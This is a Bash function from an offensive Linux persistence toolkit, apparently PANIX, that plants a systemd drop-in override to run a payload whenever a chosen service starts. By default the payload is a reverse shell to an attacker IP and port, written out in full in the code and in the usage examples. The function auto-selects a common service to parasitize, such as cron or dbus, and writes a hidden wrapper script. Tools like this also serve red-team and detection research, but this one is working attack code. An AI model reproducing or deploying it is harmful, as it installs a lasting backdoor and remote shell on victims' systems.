setup_systemd_dropin() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_service=""

	# Systemd .conf drop-in override persistence.
	#
	# Abuses systemd's override mechanism to inject an ExecStartPost=
	# directive into an existing service. The payload fires every time
	# the service (re)starts — including at boot — without modifying
	# the original unit file.
	#
	# Root path:  /etc/systemd/system/<service>.service.d/override.conf
	# User path:  ~/.config/systemd/user/<service>.service.d/override.conf
	#
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd-system.conf.html

	usage_systemd_dropin() {
		echo "Usage: ./panix.sh --systemd-dropin [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --service <name>                   Target service to parasitize (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --service <name>                   Target service to parasitize (required for --custom)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--service )
				shift
				target_service="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — parasitizes a system service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as root — target specific service):"
				echo "sudo ./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337 --service cron"
				echo ""
				echo "--default (as user — parasitizes a user service):"
				echo "./panix.sh --systemd-dropin --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --systemd-dropin --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &' --service ssh"
				exit 0
				;;
			--help|-h )
				usage_systemd_dropin
				exit 0
				;;
			* )
				echo "Invalid option for --systemd-dropin: $1"
				echo "Try './panix.sh --systemd-dropin --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --systemd-dropin --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
		if [[ -z $target_service ]]; then
			echo "Error: --service must be specified when using --custom."
			echo "Try './panix.sh --systemd-dropin --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Auto-detect a suitable target service
	# ================================================================
	# Pick a commonly-running service to parasitize. The payload runs
	# via ExecStartPost= so the real service functions normally.
	#
	# Requirements for a good target:
	#   1. The service must be ENABLED (starts at boot / login)
	#   2. The service must NOT be socket-activated — on Ubuntu 24.04+,
	#      ssh uses ssh.socket, meaning ssh.service never starts on its
	#      own at boot. A drop-in on ssh.service would only fire on
	#      manual restart, not on reboot.
	#   3. The service should be present across most distributions.

	# Helper: check if a service is socket-activated (has a matching .socket unit)
	is_socket_activated() {
		local svc="$1"
		systemctl cat "${svc}.socket" &>/dev/null && \
			systemctl is-enabled "${svc}.socket" &>/dev/null
	}

	if [[ -z "$target_service" ]]; then
		if check_root; then
			# System services — ordered by reliability for boot persistence.
			# ssh/sshd are deprioritized because modern distros use socket
			# activation (ssh.socket) which bypasses ssh.service at boot.
			local candidates=(
				"cron"
				"crond"
				"rsyslog"
				"NetworkManager"
				"systemd-logind"
				"systemd-journald"
				"dbus"
				"polkit"
				"ssh"
				"sshd"
			)

			for candidate in "${candidates[@]}"; do
				# Must be enabled (starts at boot)
				if ! systemctl is-enabled "${candidate}.service" &>/dev/null; then
					continue
				fi
				# Skip socket-activated services — the .service unit
				# won't start on its own at boot
				if is_socket_activated "$candidate"; then
					echo "[*] Skipping ${candidate}.service (socket-activated, won't start at boot)."
					continue
				fi
				# Verify it's actually running
				if systemctl is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		else
			# User services — pick from common user session services.
			# These start when the user session begins (graphical login).
			local candidates=(
				"pipewire"
				"pulseaudio"
				"dbus"
				"gpg-agent"
				"at-spi-dbus-bus"
			)

			for candidate in "${candidates[@]}"; do
				if systemctl --user is-active "${candidate}.service" &>/dev/null; then
					target_service="$candidate"
					break
				fi
			done
		fi

		if [[ -z "$target_service" ]]; then
			echo "[-] Error: Could not auto-detect a suitable running service."
			echo "    Specify a target with --service <name>."
			exit 1
		fi

		echo "[*] Auto-detected target service: ${target_service}.service"
	else
		# Validate user-specified service exists
		if check_root; then
			if ! systemctl cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known system service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
			# Warn about socket-activated services
			if is_socket_activated "$target_service"; then
				echo "[!] Warning: '${target_service}.service' appears to be socket-activated."
				echo "[!] The drop-in may NOT fire on boot (only on manual restart)."
				echo "[!] Consider using a non-socket-activated service like 'cron' instead."
			fi
		else
			if ! systemctl --user cat "${target_service}.service" &>/dev/null; then
				echo "[-] Warning: '${target_service}.service' does not appear to be a known user service."
				echo "    Proceeding anyway — the drop-in will take effect if the service is installed later."
			fi
		fi
		echo "[*] Target service: ${target_service}.service"
	fi

	# ================================================================
	# Deploy the drop-in override
	# ================================================================
	# We use a wrapper script instead of inlining the payload in
	# ExecStartPost=. This avoids:
	#   1. Nested quoting issues (systemd's exec parser breaks on
	#      single quotes inside single-quoted /bin/sh -c '...' args)
	#   2. Boot timing — the wrapper includes a small delay so the
	#      network is up before the reverse shell connects.
	#
	# The drop-in override .conf points ExecStartPost= at the wrapper.

	local dropin_dir=""
	local dropin_conf=""
	local wrapper_script=""

	if check_root; then
		dropin_dir="/etc/systemd/system/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="/usr/local/lib/.panix-dropin.sh"
	else
		dropin_dir="${HOME}/.config/systemd/user/${target_service}.service.d"
		dropin_conf="${dropin_dir}/override.conf"
		wrapper_script="${HOME}/.local/lib/.panix-dropin.sh"
	fi

	mkdir -p "$dropin_dir"
	mkdir -p "$(dirname "$wrapper_script")"

	# Create the wrapper script.
	# The sleep gives the network stack time to initialise on boot.
	printf '#!/bin/sh\n# PANIX\nsleep 10\n%s\n' "$payload" > "$wrapper_script"
	chmod 0755 "$wrapper_script"
	echo "[+] Created wrapper script: $wrapper_script"

	# Write the drop-in override
	printf '# PANIX\n[Service]\nExecStartPost=%s\n' "$wrapper_script" > "$dropin_conf"

	if [[ ! -f "$dropin_conf" ]]; then
		echo "[-] Error: Failed to create drop-in override at $dropin_conf."
		exit 1
	fi

	chmod 0644 "$dropin_conf"
	echo "[+] Created drop-in override: $dropin_conf"

	# Fix ownership when running as root for non-root users' user services
	if check_root && [[ "$dropin_dir" == /home/* ]]; then
		local home_dir
		home_dir=$(echo "$dropin_dir" | grep -oP '^/home/[^/]+')
		local owner
		owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
		if [[ -n "$owner" ]]; then
			chown -R "$owner" "${home_dir}/.config/systemd"
			chown "$owner" "$wrapper_script"
			chown "$owner" "$(dirname "$wrapper_script")"
		fi
	fi

	# Reload the daemon so systemd picks up the new drop-in
	if check_root; then
		systemctl daemon-reload
		echo "[+] Reloaded systemd daemon."
	else
		systemctl --user daemon-reload
		echo "[+] Reloaded user systemd daemon."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Systemd drop-in persistence established!"
	echo "[*] Drop-in:  $dropin_conf"
	echo "[*] Wrapper:  $wrapper_script"
	echo "[*] Payload fires via ExecStartPost= every time ${target_service}.service starts."
	if check_root; then
		echo "[*] To trigger immediately: sudo systemctl restart ${target_service}.service"
	else
		echo "[*] To trigger immediately: systemctl --user restart ${target_service}.service"
	fi
	echo "[*] Persistence survives reboots — the drop-in loads automatically."
}
